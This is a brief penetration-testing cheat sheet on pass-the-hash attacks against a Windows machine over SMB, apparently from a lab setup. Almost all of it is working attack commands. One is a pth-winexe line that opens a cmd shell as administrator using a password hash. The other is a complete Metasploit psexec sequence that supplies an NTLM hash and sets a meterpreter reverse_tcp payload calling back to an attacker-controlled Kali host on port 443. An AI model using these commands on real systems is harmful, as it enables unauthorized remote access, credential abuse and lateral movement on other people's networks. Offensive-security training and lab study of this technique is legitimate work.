-   Pass the hash
    -   Allows you to pass the hash value for a password instead of password
    -   Shell will PTH-WINEXE
        -   `pth-winexe -U administrator% //10.0.0.230 cmd`
    -   Shell with Metasploit
        -   ```
            search psexec
            use exploit/windows/smb/psexec
            set payload windows/meterpreter/reverse_tcp
            set LHOST 10.0.0.243 (Kali)
            set LPORT 443
            set RHOST 10.0.0.230 (Win2kR2)
            set SMBPass AAD3B435B51404EEAAD3B435B51404EE:A0C472FF1EF63D13F12F347B02CAC336
            set SMBUser administrator
            exploit
            shell
            ```